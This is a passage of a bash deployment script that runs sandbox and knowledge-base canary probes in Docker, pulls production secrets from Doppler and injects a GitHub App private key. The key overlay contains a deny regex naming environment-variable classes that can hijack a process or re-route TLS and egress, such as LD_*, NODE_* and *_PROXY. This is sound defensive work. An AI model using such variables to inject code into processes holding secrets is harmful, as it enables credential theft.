      verdict="workspace_isolation_failed"
      reason="vacuous_green_no_tests_passed"
    fi
  else
    # Diagnostics, sanitized through _cred_err_tail (the shared
    # secret-shape/env-value scrubber the blocking bwrap probe uses — a bare
    # `tr -dc` fold would let a runc-formatted error carry an env value onto
    # journald/Sentry). Vitest writes failure detail to STDOUT (stderr's first
    # line is its decorative banner), so prefer the first `FAIL <file>`/
    # `AssertionError` line of `out`; fall back to docker's own stderr line.
    # (while-read, not `grep -m1`: an early-exiting grep SIGPIPEs its producer
    # under pipefail — the grep-q-pipe-guard lint's banned shape, #9217.)
    test_detail=""
    while IFS= read -r _line; do
      if [[ "$_line" =~ FAIL\ +[^[:space:]]|AssertionError ]]; then
        test_detail="$_line"; break
      fi
    done <<< "$out"
    if [[ -z "$test_detail" ]]; then
      test_detail="$(head -1 "$err_file" 2>/dev/null)"
    fi
    docker_err="$(_cred_err_tail "$test_detail" | cut -c1-120)"
    case "$exec_rc" in
      124)
        verdict="workspace_isolation_timeout"
        reason="host_timeout_${WORKSPACE_ISOLATION_TIMEOUT}s${docker_err:+: $docker_err}" ;;
      125|126|127)
        verdict="canary_infra_error"
        reason="docker_exec_rc_${exec_rc}${docker_err:+: $docker_err}" ;;
      *)
        verdict="workspace_isolation_failed"
        reason="vitest_rc_${exec_rc}${docker_err:+: $docker_err}" ;;
    esac
  fi
  if [[ "$err_file" != "/dev/null" ]]; then rm -f "$err_file" 2>/dev/null || true; fi
  write_workspace_isolation_state "$verdict" "$reason"
  logger -t "$LOG_TAG" "WORKSPACE_ISOLATION: verdict=$verdict reason=$reason" || true
  echo "Workspace isolation probe (non-blocking): verdict=$verdict reason=$reason"
  # Page only on a RED verdict — canary_infra_error is expected during the
  # dark-launch window (pre-tooling canary images) and must not page, and a
  # green probe never pages.
  if [[ "$verdict" == "workspace_isolation_failed" || "$verdict" == "workspace_isolation_timeout" ]]; then
    workspace_isolation_sentry_event "$verdict" "$reason" || true
  fi
  return 0
}

# sdk_bash_smoke_stale_event: the persistent-blindness warning of the SDK Bash smoke (#10453). Three smoke_infra_error
# verdicts in a row mean the smoke cannot see anything (a Dockerfile regression that drops the probe, a broken exec path), and an
# infra error never pages, so a dead probe would otherwise stay silent forever. A journald row plus a Sentry WARNING (op
# sandbox-canary, level warning): deliberately not the SANDBOX_CANARY_FAIL marker the Better Stack alert keys on, so it never
# emails. Best-effort + env-guarded, fail-open under set -e (mirrors cosign_verify_event).
sdk_bash_smoke_stale_event() {
  local n="$1" reason="$2" what msg
  if [[ "$reason" == "ledger_write_failed" ]]; then
    # Its own wording: the counter did NOT advance in the ledger (the write failed), so "N deploys in a row" would be false.
    what="SDK smoke ledger write failed (consecutive_infra_error not advanced)"
    msg="SDK smoke ledger write failed (consecutive_infra_error not advanced)"
  else
    what="the smoke has not produced a verdict for $n deploys in a row"
    msg="sdk bash smoke stale: $n consecutive smoke_infra_error ($reason) - the deploy-time Bash check is blind"
  fi
  logger -t "$LOG_TAG" "SDK_BASH_SMOKE_STALE: consecutive_infra_error=$n last_reason=$reason ($what; warning, not a page)" || true
  if [[ -n "${SENTRY_INGEST_DOMAIN:-}" && -n "${SENTRY_PROJECT_ID:-}" && -n "${SENTRY_PUBLIC_KEY:-}" ]]; then
    local payload
    payload="$(jq -n --arg n "$n" --arg r "$reason" --arg m "$msg" \
      '{message: $m,
        level: "warning", platform: "other", logger: "ci-deploy",
        tags: {feature: "agent-sandbox", op: "sandbox-canary", verdict: "smoke_infra_error", event: "sdk_bash_smoke_stale"},
        extra: {consecutive_infra_error: $n, reason: $r}}' 2>/dev/null)" || return 0
    curl --disable --noproxy '*' -s -o /dev/null --max-time 10 -X POST \
      "https://${SENTRY_INGEST_DOMAIN}/api/${SENTRY_PROJECT_ID}/store/" \
      -H "Content-Type: application/json" \
      -H "X-Sentry-Auth: Sentry sentry_version=7, sentry_key=${SENTRY_PUBLIC_KEY}" \
      -d "$payload" 2>/dev/null \
      || logger -t "$LOG_TAG" "SDK_BASH_SMOKE: Sentry POST failed" || true
  fi
  return 0
}

# run_kb_semantic_canary_probe: BLOCKING canary gate (#13311, ADR-337; promoted per CTO Ruling T2, 2026-12-06
# after #13455 72h OOM soak passed). Runs weight-free integrity, module-resolve, and node:sqlite FTS5
# verification inside the canary container without loading ONNX weights (<15 MiB RSS within 1536m cap).
# Pre-check absence (`pre_rc != 0`, verdict=probe_absent) and #4941 infra exit codes
# (124/125/126/127/137/143, verdict=infra_error) stay non-blocking (return 0) so rollbacks to
# pre-Stage-3 images and transient daemon/timeout/OOM-killer hiccups never falsely roll back deploys.
# Any other non-zero exit blocks promotion (sets canary_kb_semantic_probe_failed and returns 1).
KB_SEMANTIC_CANARY_PROBE="${KB_SEMANTIC_CANARY_PROBE:-/app/scripts/kb-semantic-canary-probe.mjs}"
KB_SEMANTIC_CANARY_PROBE_TIMEOUT="${KB_SEMANTIC_CANARY_PROBE_TIMEOUT:-15}"
run_kb_semantic_canary_probe() {
  local ctr="soleur-web-platform-canary"
  local pre_rc=0 probe_rc=0 out=""
  if timeout "$KB_SEMANTIC_CANARY_PROBE_TIMEOUT" docker exec "$ctr" /bin/sh -c 'test -f "$1"' sh "$KB_SEMANTIC_CANARY_PROBE" >/dev/null 2>&1 200>&-; then
    pre_rc=0
  else
    pre_rc=$?
  fi
  if [[ "$pre_rc" -ne 0 ]]; then
    logger -t "$LOG_TAG" "KB_SEMANTIC_CANARY_PROBE verdict=probe_absent pre_rc=${pre_rc} non_blocking=true" || true
    return 0
  fi
  if out="$(timeout "$KB_SEMANTIC_CANARY_PROBE_TIMEOUT" docker exec "$ctr" env -i PATH=/usr/local/bin:/usr/bin:/bin node "$KB_SEMANTIC_CANARY_PROBE" 2>&1 200>&-)"; then
    probe_rc=0
  else
    probe_rc=$?
  fi
  out="$(printf '%s' "$out" | LC_ALL=C tr '\r\n' '  ' | LC_ALL=C tr -cd '\040-\176' | LC_ALL=C cut -c1-480)" || out=""
  if [[ "$probe_rc" -eq 0 ]]; then
    logger -t "$LOG_TAG" "KB_SEMANTIC_CANARY_PROBE verdict=ok rc=0 blocking=true detail=${out}" || true
    return 0
  fi
  case "$probe_rc" in
    124|125|126|127|137|143)
      logger -t "$LOG_TAG" "KB_SEMANTIC_CANARY_PROBE verdict=infra_error rc=${probe_rc} non_blocking=true detail=${out}" || true
      return 0
      ;;
  esac
  logger -t "$LOG_TAG" "KB_SEMANTIC_CANARY_PROBE verdict=fail rc=${probe_rc} blocking=true detail=${out}" || true
  CANARY_FAIL_REASON="canary_kb_semantic_probe_failed"
  return 1
}

# run_sdk_bash_smoke: NON-BLOCKING dark-launch (#10453; wg-dark-launch-deploy-gates; ADR-079 addendum 2026-10-19). The faithful
# canary's replay ends in `-- true` and never runs the process the Agent SDK wraps around every sandboxed Bash command, so a
# green canary over a total Bash outage was possible (#10445, ten days). This runs TWO real Bash calls end to end (the real
# Agent SDK, the shipped shim and the production sandbox config) in the CANARY container via the baked probe, records the
# verdict to its own ledger, and pages through journald (the faithful_canary_sandbox_broken alert) on a failure. It NEVER
# changes the deploy's outcome: every verdict returns 0, the call site is `|| true`, no verdict rolls back or aborts.
#
# Probe contract (infra/lib/sdk-bash-probe.mjs, SMOKE=1): prints one `SDK_BASH_RESULT {verdict,reason,coverage}` line, preceded by
# one `SDK_BASH_DISPATCHED` line once the Bash tool_use turn has been delivered (the `grep '^SDK_BASH_RESULT '` parse ignores it).
#   pass                  two Bash calls each returned their own nonce and in-sandbox proof of the shim (reason
#                         `ok evidence=in_sandbox`) AND coverage is sdk_wrapper_shim_prodtuple
#   sdk_bash_smoke_failed Bash was dispatched and no verified nonce came back (error, no nonce, hang): signature-independent; or
#                         `shim_bypassed ...`: at least one Bash call ran without the shim, so tenant isolation is off
#                         (canary-probe-set.md, "Rollback for a bypassed shim")
#   smoke_infra_error     Bash was never dispatched; the shim evidence could not be measured (shim_evidence_missing); also a pass-shaped result with coverage replay_only (a HOLD)
# docker-exec classification (the #4941 false-rollback guard): a non-zero rc whose output already carries the WHOLE LINE
# `SDK_BASH_DISPATCHED` (Bash was handed to the SDK, so a hang or a death after that is the #10445 shape) is sdk_bash_smoke_failed:
# 124 as host_timeout_<N>s, any other rc as probe_rc_<N>_after_dispatch, EXCEPT 137 and 143 (SIGKILL / SIGTERM: the OOM killer, a
# container stop or a deploy-side signal, not a Bash result), which are smoke_infra_error probe_killed_rc_<N>. Without the marker
# a 124 is a daemon stall or a wedged node start (smoke_infra_error host_timeout_before_dispatch), 125/126/127 (daemon /
# not-executable / not-found) are docker_exec_rc_<N> and any other rc (the probe crashed before printing) is probe_rc_<N>, all
# smoke_infra_error. The ONE pre-exec (probe presence + container HOME, capped by SDK_BASH_SMOKE_PREEXEC_TIMEOUT) maps rc 66 ONLY
# to `probe_absent` (an image that predates the probe); its 124 is host_timeout_before_dispatch and every other non-zero rc
# (docker's 125/126/127, a missing container's 1) is `preflight_rc_<N>` with docker's first scrubbed stderr line, all
# smoke_infra_error. A nonce that /dev/urandom could not supply is `nonce_unavailable` (never a $RANDOM-derived nonce, the nonce
# is the proof the tool_result came from this run; the probe verifies the TRANSFORMED nonce its command computes, so a result
# that merely quotes the command text cannot pass).
# Total time: SDK_BASH_SMOKE_PREEXEC_TIMEOUT (20 s) + SDK_BASH_SMOKE_TIMEOUT (150 s), each a separate `timeout`, plus the bounded
# DIAG bundle after a failure page.
# Ordering (2026-10-19 review ruling; rationale: ADR-079 addendum): the call site is AFTER github_app_key_canary_check, under its own CANARY_HEALTHY check. The
# canary runs with `--memory 1536m --memory-swap 1536m` and already hosts the Next server; a probe OOM, or a probe still running
# after a host-cap 124 (only the `docker exec` client is killed), could fail the key gate and roll back a healthy deploy. After the
# gate the canary is torn down immediately, so the smoke cannot change the outcome even indirectly.
# Targeting: ONLY soleur-web-platform-canary, never the live prod container. Ledger: ONE atomic write through
# write_sandbox_canary_state (the extra-JSON argument carries coverage and consecutive_infra_error), read back afterwards: a
# failed write can never leave a coverage-less pass (it is reported smoke_infra_error reason=ledger_write_failed instead).
# Exec envelope: the canary's Config.Env is the FULL prd env and the probe copies process.env into the SDK child, so the exec is
# `/usr/bin/env -i` with an explicit allowlist and a decoy ANTHROPIC_API_KEY (no `-u`), under a host `timeout`, with the
# container's real HOME (the transcript mask derives from it; /tmp would silently change it).
# Gate: sets the global SDK_BASH_GATE_WOULD_BLOCK (1 only for a bypassed shim). The function itself never blocks: the call site
# reads the global, together with SDK_BASH_GATE_ARMED.
run_sdk_bash_smoke() {
  SDK_BASH_GATE_WOULD_BLOCK=0 # before any return: the call site reads it under set -u
  if [[ "$SDK_BASH_SMOKE_LEDGER_ALIAS" == "1" ]]; then
    return 0 # aliased ledger: refuse to write into another canary's ledger
  fi
  local ctr="soleur-web-platform-canary"
  local verdict reason coverage="" exec_rc=0 out="" err_file docker_err home="" nonce="" t0
  local prior_ledger prior_cie=0 cie=0 extra ledger_ok=0 pre_rc=0 stale_emitted=0 ledger_ours=0
  t0="$(date +%s)"
  err_file="$(mktemp 2>/dev/null || echo /dev/null)"
  # ONE capped pre-exec (was two bare execs): probe presence (rc 66) and the container's real HOME in a single `docker exec`
  # under its own short cap, so a wedged daemon cannot stall the deploy outside it. `if` (not a bare capture): a failed exec must
  # not abort under set -e. rc 66 is the ONLY "probe absent" answer; the cap's 124 and every other non-zero rc (docker's own
  # 125/126/127, a missing container) are an infra error that names the rc, with docker's first stderr line (scrubbed, then cut).
  if home="$(timeout "$SDK_BASH_SMOKE_PREEXEC_TIMEOUT" docker exec "$ctr" /bin/sh -c 'test -f "$1" || exit 66; printf %s "$HOME"' sh "$SDK_BASH_SMOKE_PROBE" 2>"$err_file")"; then
    pre_rc=0
  else
    pre_rc=$?
  fi
  if [[ "$pre_rc" -eq 124 ]]; then
    verdict="smoke_infra_error"; reason="host_timeout_before_dispatch: preflight"
  elif [[ "$pre_rc" -ne 0 ]]; then
    docker_err="$(_cred_err_tail "$(head -1 "$err_file" 2>/dev/null)" | cut -c1-120)"
    if [[ "$pre_rc" -eq 66 ]]; then
      verdict="smoke_infra_error"; reason="probe_absent${docker_err:+: $docker_err}"
    else
      verdict="smoke_infra_error"; reason="preflight_rc_${pre_rc}${docker_err:+: $docker_err}"
    fi
  else
    nonce="$(od -An -N16 -tx1 /dev/urandom 2>/dev/null | tr -d ' \n' || true)"
    if ! [[ "$nonce" =~ ^[0-9a-f]{32}$ ]]; then
      verdict="smoke_infra_error"; reason="nonce_unavailable"
    elif ! [[ "$home" =~ ^/[A-Za-z0-9._/-]+$ ]]; then
      verdict="smoke_infra_error"; reason="container_home_unresolved"
    else
      # `if` (not a bare capture + `exec_rc=$?`): under `set -e` a failed exec aborts before the read.
      if out="$(timeout "$SDK_BASH_SMOKE_TIMEOUT" docker exec -w /app "$ctr" /usr/bin/env -i \
          PATH=/usr/local/bin:/usr/bin:/bin HOME="$home" APP=/app SMOKE=1 NONCE="$nonce" \
          ANTHROPIC_API_KEY=decoy-api-key-sentinel \
          node "$SDK_BASH_SMOKE_PROBE" 2>"$err_file")"; then
        exec_rc=0
      else
        exec_rc=$?
      fi
      docker_err="$(_cred_err_tail "$(head -1 "$err_file" 2>/dev/null)" | cut -c1-120)"
      # The mapping is the shared function (sdk-bash-verdict.sh): ONE definition for this smoke and the runtime synthetic.
      if declare -F sdk_bash_map_result >/dev/null 2>&1; then
        sdk_bash_map_result "$exec_rc" "$out" "$docker_err" "$SDK_BASH_SMOKE_TIMEOUT"
        verdict="$SBV_VERDICT"; reason="$SBV_REASON"; coverage="$SBV_COVERAGE"
      else
        verdict="smoke_infra_error"; reason="verdict_lib_absent"; coverage=""
      fi
    fi
  fi
  if [[ "$err_file" != "/dev/null" ]]; then rm -f "$err_file" 2>/dev/null || true; fi
  # The reason rides journald, Sentry and the deploy-status frame: scrub it (secret shapes, env values, control chars) and cap it.
  reason="$(_cred_err_tail "$reason" | cut -c1-200)"
  # Decided here, from this run's own verdict: the ledger write below can fail, and a ledger can hold an older deploy's verdict.
  if [[ "$verdict" == "sdk_bash_smoke_failed" && "$reason" == shim_bypassed* ]]; then SDK_BASH_GATE_WOULD_BLOCK=1; fi

  # Stale-probe counter: bumped on an infra error, reset by any other verdict. Foreign-stamped ledgers
  # contribute nothing (the write_sandbox_canary_state guard).
  if [[ -f "$SDK_BASH_SMOKE_STATE_FILE" ]]; then
    prior_ledger="$(jq -r '.ledger // ""' "$SDK_BASH_SMOKE_STATE_FILE" 2>/dev/null || echo '')"
    if [[ -z "$prior_ledger" || "$prior_ledger" == "$SDK_BASH_SMOKE_LEDGER_STAMP" ]]; then
      prior_cie="$(jq -r '.consecutive_infra_error // 0' "$SDK_BASH_SMOKE_STATE_FILE" 2>/dev/null || echo 0)"
      [[ "$prior_cie" =~ ^[0-9]+$ ]] || prior_cie=0
    fi
  fi
  if [[ "$verdict" == "smoke_infra_error" ]]; then cie=$((prior_cie + 1)); else cie=0; fi
  extra="$(jq -nc --arg c "$coverage" --argjson n "$cie" '{coverage:$c, consecutive_infra_error:$n}' 2>/dev/null || echo '{}')"
  write_sdk_bash_smoke_state "$verdict" "$reason" "$extra"
  # write_sandbox_canary_state always returns 0 (it must never abort a deploy), so read the ledger back: the new verdict, its
  # coverage and a fresh timestamp must be there, or the write did not land.
  if jq -e --arg v "$verdict" --arg c "$coverage" --argjson t0 "$t0" --arg stamp "$SDK_BASH_SMOKE_LEDGER_STAMP" \
      '.verdict == $v and (.coverage // "") == $c and ((.checked_at // 0) >= $t0) and .ledger == $stamp' \
      "$SDK_BASH_SMOKE_STATE_FILE" >/dev/null 2>&1; then
    ledger_ok=1
  fi
  if [[ "$ledger_ok" != "1" ]]; then
    logger -t "$LOG_TAG" "SDK_BASH_SMOKE: ledger_write_failed state_file=$SDK_BASH_SMOKE_STATE_FILE intended_verdict=$verdict" || true
    # A failed write means the stale-probe counter cannot accumulate in the ledger, so a persistent write failure would stay
    # silent forever: warn from here with the prior counter + 1 (and never again below for the same deploy).
    sdk_bash_smoke_stale_event "$((prior_cie + 1))" "ledger_write_failed" || true
    stale_emitted=1
    if [[ "$verdict" == "pass" ]]; then
      # Never report (or count) a pass whose coverage-bearing record did not land.
      verdict="smoke_infra_error"; reason="ledger_write_failed"; coverage=""
    elif [[ "$verdict" == "sdk_bash_smoke_failed" ]]; then
      # A failed verdict that did not land must not leave the PREVIOUS record behind: a stale consecutive_pass would keep
      # reading as a soak that this failure should have reset. Remove ONLY a record that is ours (ledger stamp checked first)
      # and OLDER than this run (checked_at < t0), so a record that did land is never deleted; an unparseable file goes too.
      # The removal needs the directory permission whose absence usually broke the write: when it is not writable the stale
      # record survives (the page and the stale warning above still fire).
      if jq -e --argjson t0 "$t0" --arg stamp "$SDK_BASH_SMOKE_LEDGER_STAMP" \
          '((.ledger // "") == "" or .ledger == $stamp) and ((.checked_at // 0) < $t0)' \
          "$SDK_BASH_SMOKE_STATE_FILE" >/dev/null 2>&1 \
        || { [[ -f "$SDK_BASH_SMOKE_STATE_FILE" ]] && ! jq -e . "$SDK_BASH_SMOKE_STATE_FILE" >/dev/null 2>&1; }; then
        ledger_ours=1
      fi
      if [[ "$ledger_ours" == "1" ]]; then rm -f "$SDK_BASH_SMOKE_STATE_FILE" 2>/dev/null || true; fi
    fi
  fi
  # image_tag: the row history is how a rollback finds the last version that passed with evidence.
  logger -t "$LOG_TAG" "SDK_BASH_SMOKE: verdict=$verdict reason=$reason coverage=$coverage gate_armed=$SDK_BASH_GATE_ARMED would_block=$SDK_BASH_GATE_WOULD_BLOCK image_tag=${TAG:-} elapsed_s=$(( $(date +%s) - t0 ))" || true
  echo "SDK Bash smoke: verdict=$verdict reason=$reason coverage=$coverage"
  if [[ "$verdict" == "sdk_bash_smoke_failed" ]]; then
    # The page: ONE journald row per failed deploy. Verdict `sandbox_broken` + the `sdk_bash_smoke_failed` reason prefix + op
    # `sandbox-canary` is the contract of the faithful_canary_sandbox_broken alert (its drift guard reads this very line).
    local outcome=""
    if [[ "$SDK_BASH_GATE_ARMED" == "1" && "$SDK_BASH_GATE_WOULD_BLOCK" == "1" ]]; then
      outcome="deploy BLOCKED, the previous container still serves"
    fi
    sandbox_canary_sentry_event sandbox_broken "sdk_bash_smoke_failed: ${reason}" "" "sandbox-canary" "$outcome" || true
    # After the page, so a slow bundle never delays it.
    emit_canary_sandbox_diag sdk_smoke || true
  elif [[ "$verdict" == "smoke_infra_error" && "$cie" -ge 3 && "$stale_emitted" != "1" ]]; then
    sdk_bash_smoke_stale_event "$cie" "$reason" || true
  fi
  return 0
}

# _atomic_write <dest> <content>: temp file in the SAME directory as <dest> (so the rename is atomic
# on one filesystem), then `mv -f` — <dest> holds the old bytes or the new bytes, never a torn write.
# Returns 1 (temp removed) on any failure; callers decide whether that is fatal (the quiesce marker)
# or best-effort (write_seccomp_profile_hash). One helper, so the mktemp+redirect+rename shape lives
# in one place instead of being re-spelled at every durable write.
_atomic_write() {
  local dest="$1" content="$2" tmp
  tmp="$(mktemp "${dest}.XXXXXX" 2>/dev/null)" || return 1
  if ! printf '%s\n' "$content" > "$tmp" 2>/dev/null || ! mv -f "$tmp" "$dest" 2>/dev/null; then
    rm -f "$tmp" 2>/dev/null || true
    return 1
  fi
  return 0
}

# write_seccomp_profile_hash: record the sha256 of the seccomp profile the prod
# container was JUST started with (#5875 item 4 / ADR-079). The container loads
# the profile at `docker run --security-opt seccomp=<host file>`, so the sha256 of
# that host file at container-start time IS the "loaded" profile hash. Surfaced on
# /hooks/deploy-status by cat-deploy-state.sh (seccomp_profile_sha256), it lets
# apply-deploy-pipeline-fix.yml assert loaded==committed with NO SSH — the
# "applied ≠ loaded" gap that let a #5874-style recovery fix "apply" without ever
# loading. Always returns 0: recording the hash must never abort a succeeded deploy.
write_seccomp_profile_hash() {
  local host_path="${1:-$SECCOMP_PROFILE_HOST_PATH}" sha="" content now
  now="$(date +%s)"
  # cut the leading 64-hex field from `sha256sum`; empty (→ JSON "") if the
  # profile file is absent (e.g. a host predating docker_seccomp_config, or the
  # test harness). The existence guard + `|| true` keep a missing file from
  # tripping `set -euo pipefail` and aborting a SUCCEEDED deploy — this is a
  # best-effort observability write, never a gate (mirrors write_sandbox_canary_state).
  if [[ -f "$host_path" ]]; then
    sha="$(sha256sum "$host_path" 2>/dev/null | cut -d' ' -f1 || true)"
  fi
  [[ "$sha" =~ ^[0-9a-f]{64}$ ]] || sha=""
  content="$(jq -nc --arg sha "$sha" --argjson ts "$now" \
    '{seccomp_profile_sha256:$sha, loaded_at:$ts}' 2>/dev/null)" || return 0
  _atomic_write "$SECCOMP_PROFILE_STATE_FILE" "$content" || true
  return 0
}

# #10479 (ADR-321): host :443 pre-swap check. The prod `docker run` publishes `-p 0.0.0.0:443:3443`;
# the canary deliberately does not, so a conflict on host :443 (a stray listener, a stale docker-proxy)
# would otherwise surface only AFTER the old container was stopped and removed, and the
# production_start_failed arm does not restart the previous image. So refuse here, before any
# container is touched, and the old container keeps serving. Fails CLOSED: if `ss` is missing or errors
# the answer is unknown and the deploy is refused with a distinct reason.
# Skipped when the running prod container already publishes 3443: it owns :443, a redeploy is fine.
# Sets HOST_443_REASON (a fixed literal; final_write_state splices the reason into JSON unquoted).
HOST_443_REASON=""
host_443_preflight() {
  local listeners
  if docker port soleur-web-platform 3443/tcp >/dev/null 2>&1; then
    return 0
  fi
  if ! listeners="$(ss -ltnH 'sport = :443' 2>/dev/null)"; then
    HOST_443_REASON="host_443_check_unavailable"
    return 1
  fi
  if [[ -n "$listeners" ]]; then
    HOST_443_REASON="host_443_in_use"
    return 1
  fi
  return 0
}

# Resolve env file: download secrets from Doppler to a temp file (chmod 600).
# Cleaned up automatically via EXIT trap after resolve_env_file. Exits on any failure -- no fallback.
resolve_env_file() {
  if ! command -v doppler >/dev/null 2>&1; then
    logger -t "$LOG_TAG" "FATAL: Doppler CLI not installed"
    echo "Error: Doppler CLI not installed on this server" >&2
    final_write_state 1 "doppler_unavailable"
    exit 1
  fi

  if [[ -z "${DOPPLER_TOKEN:-}" ]]; then
    logger -t "$LOG_TAG" "FATAL: DOPPLER_TOKEN not set"
    echo "Error: DOPPLER_TOKEN environment variable not set" >&2
    final_write_state 1 "doppler_token_missing"
    exit 1
  fi

  local tmpenv
  tmpenv=$(mktemp /tmp/doppler-env.XXXXXX)
  chmod 600 "$tmpenv"

  local doppler_output doppler_stderr_file
  doppler_stderr_file=$(mktemp /tmp/doppler-stderr.XXXXXX)
  if ! doppler_output=$(doppler secrets download --no-file --format docker --project soleur --config prd 2>"$doppler_stderr_file"); then
    local doppler_stderr
    doppler_stderr=$(cat "$doppler_stderr_file")
    logger -t "$LOG_TAG" "FATAL: Doppler secrets download failed: $doppler_stderr"
    rm -f "$tmpenv" "$doppler_stderr_file"
    echo "Error: Failed to download secrets from Doppler: $doppler_stderr" >&2
    final_write_state 1 "doppler_fetch_failed"
    exit 1
  fi
  rm -f "$doppler_stderr_file"

  echo "$doppler_output" > "$tmpenv"
  echo "$tmpenv"
  return 0
}

# >>> github-app-key-overlay >>>
# Byte-identical in ci-deploy.sh and soleur-host-bootstrap.sh (inside soleur-doppler-download);
# ci-deploy.test.sh Guard 7 compares the two. POSIX sh, because the boot copy runs under dash.
# Contract (#8609): knowledge-base/project/plans/
# 2026-09-30-security-evict-runtime-app-key-from-prd-reachability-plan.md §3.2-§3.4, as amended by
# the CTO ruling on PR #9263 (b)-(e). Each file defines its own emitter (<classification> <level>
# [detail]); detail is numeric or enum k=v only — never Doppler stderr, key or token bytes.
#
# overlay_github_app_key <env-file> <verified-ref>: <verified-ref> is EMPTY unless the caller proved,
# in this same run, that the image it is about to run passed the main-pinned cosign verify
# (ci-deploy: verify_image_signature rc 0; boot: the digest matches the last one ci-deploy
# verified). Anything but an exact `[<repo>@]sha256:<64 hex>` gets no key. Sets
# GITHUB_APP_KEY_SOURCE and GITHUB_APP_KEY_FETCH. The merge is atomic: a sibling temp file (named
# in _gak_tmp while it exists, so the caller's cleanup trap covers it) is renamed over <env-file>.
# Returns 0, or 1 on the runtime-hijack refusal, or 2 when the merge failed (<env-file> is then
# untouched) — both non-zero returns abort the deploy and the boot.
#
# Runtime-hijack refusal: a prd name in one of these classes can run code, or re-route TLS/egress,
# inside a process that holds the key (node, git, a shell, a TLS stack), so the key is refused to
# the whole env rather than to one name. The classes, not a name list (#8609 d): NODE_* (except
# NODE_ENV), LD_*, GLIBC_*, GIT_* (except the app's own GIT_DATA_/GIT_PROVISION_/GIT_REMOVE_/
# GIT_TRANSPORT_ config, none of which git reads), BASH_*, ENV, PATH, SHELL, HOME, TMPDIR, SSL_*,
# OPENSSL_*, CURL_*, *_PROXY, *_proxy, npm_config_*, NPM_CONFIG_*, PYTHON*, PERL*. A bare NAME
# line counts too (docker --env-file then copies the docker CLI's own value).
overlay_github_app_key() {
  GITHUB_APP_KEY_SOURCE=prd
  GITHUB_APP_KEY_FETCH=no_token
  _gak_tmp=
  if [ ! -f "$1" ] || [ ! -r "$1" ]; then
    GITHUB_APP_KEY_FETCH=merge_failed
    github_app_key_emit merge_failed error "stage=read"
    return 2
  fi
  _gak_hij=$(grep -E '^[[:space:]]*(NODE_[A-Za-z0-9_]*|LD_[A-Za-z0-9_]*|GLIBC_[A-Za-z0-9_]*|GIT_[A-Za-z0-9_]*|BASH_[A-Za-z0-9_]*|ENV|PATH|SHELL|HOME|TMPDIR|SSL_[A-Za-z0-9_]*|OPENSSL_[A-Za-z0-9_]*|CURL_[A-Za-z0-9_]*|[A-Za-z0-9_]*_PROXY|[A-Za-z0-9_]*_proxy|npm_config_[A-Za-z0-9_]*|NPM_CONFIG_[A-Za-z0-9_]*|PYTHON[A-Za-z0-9_]*|PERL[A-Za-z0-9_]*)[[:space:]]*(=|$)' "$1" \
    | grep -cvE '^[[:space:]]*(NODE_ENV|GIT_(DATA|PROVISION|REMOVE|TRANSPORT)_[A-Za-z0-9_]*)[[:space:]]*(=|$)') || _gak_hij=0
  if [ "$_gak_hij" -ne 0 ]; then
    GITHUB_APP_KEY_FETCH=env_hijack
    github_app_key_emit env_hijack error "names=$_gak_hij"
    return 1
  fi
  if [ -z "${GITHUB_APP_DOPPLER_TOKEN:-}" ]; then
    _gak_strip_customer_key "$1"
    github_app_key_emit no_token info
    return 0
  fi
  _gak_ref_ok=0
  case "${2:-}" in
    '' | *[!A-Za-z0-9@:/._-]*) ;;
    *) if printf '%s\n' "$2" | grep -cxE '([A-Za-z0-9._:/-]+@)?sha256:[0-9a-f]{64}' >/dev/null; then _gak_ref_ok=1; fi ;;
  esac
  if [ "$_gak_ref_ok" -ne 1 ]; then
    _gak_strip_customer_key "$1"
    GITHUB_APP_KEY_FETCH=unverified_image
    github_app_key_emit unverified_image error
    return 0
  fi
  # Bounded retry, like the prd download's: a transient Doppler error must not cost the key.
  # Only a non-zero exit is retried; a wrong key-line count is a deterministic answer. The fetch is
  # the single needed name with --raw, not a bulk download of the isolated project: Doppler resolves
  # secret references on computed reads, and the bulk shape injects every name the project carries.
  # `--plain` prints one CLI terminator newline after the value. A plain command substitution would strip
  # that terminator AND every newline belonging to the key, so the capture carries a control-byte sentinel
  # plus the child status: PEM base64 cannot contain that byte, the exact stdout survives, and python3 (a
  # cloud-init dependency already used by this boot script) removes exactly one terminator before encoding
  # every remaining newline as docker-format literal `\n` separators.
  # The two knobs are test seams (digits only; anything else falls back to the default).
  _gak_max=${GITHUB_APP_KEY_FETCH_ATTEMPTS:-3}
  _gak_bo=${GITHUB_APP_KEY_FETCH_BACKOFF:-2}
  case "$_gak_max" in '' | *[!0-9]*) _gak_max=3 ;; esac
  case "$_gak_bo" in '' | *[!0-9]*) _gak_bo=2 ;; esac
  _gak_try=1
  while :; do
    _gak_rc=0
    _gak_sent=$(printf '\036')
    _gak_raw=$(DOPPLER_TOKEN="$GITHUB_APP_DOPPLER_TOKEN" timeout -k 5 20 doppler secrets get GITHUB_APP_PRIVATE_KEY --plain --raw --project soleur-github-app --config prd 2>/dev/null; printf '%s%s' "$_gak_sent" "$?")
    _gak_rc=${_gak_raw##*"$_gak_sent"}
    _gak_raw=${_gak_raw%"$_gak_sent$_gak_rc"}
    case $_gak_rc in '' | *[!0-9]*) _gak_rc=1 ;; esac
    if [ "$_gak_rc" -eq 0 ] || [ "$_gak_try" -ge "$_gak_max" ]; then break; fi
    sleep $((_gak_try * _gak_bo))
    _gak_try=$((_gak_try + 1))
  done
  _gak_dl=
  if [ "$_gak_rc" -eq 0 ] && [ -n "$_gak_raw" ]; then
    _gak_line="GITHUB_APP_PRIVATE_KEY=$(printf '%s' "$_gak_raw" | python3 -c 'import sys; d=sys.stdin.buffer.read(); d=d[:-1] if d.endswith(b"\n") else d; sys.stdout.write(d.decode("ascii").replace("\\", "\\\\").replace("\r", "\\r").replace("\n", "\\n"))' 2>/dev/null)"
    _gak_dl=$_gak_line
  fi
  unset _gak_raw
  _gak_n=$(printf '%s\n' "$_gak_dl" | grep -cE '^GITHUB_APP_PRIVATE_KEY=.') || _gak_n=0
  if [ "$_gak_rc" -ne 0 ] || [ "$_gak_n" -ne 1 ]; then
    _gak_strip_customer_key "$1"
    GITHUB_APP_KEY_FETCH=failed
    github_app_key_emit fetch_failed error "rc=$_gak_rc key_lines=$_gak_n len=${#_gak_dl} attempts=$_gak_try"
    unset _gak_dl
    return 0
  fi
  _gak_line=$(printf '%s\n' "$_gak_dl" | grep -E '^GITHUB_APP_PRIVATE_KEY=.') || _gak_line=
  _gak_grc=0
  _gak_rest=$(grep -vE '^GITHUB_APP_PRIVATE_KEY=' "$1") || _gak_grc=$?
  # grep -v: rc 1 = every line was a key line (an empty rest is fine); rc 2+ = a read error.
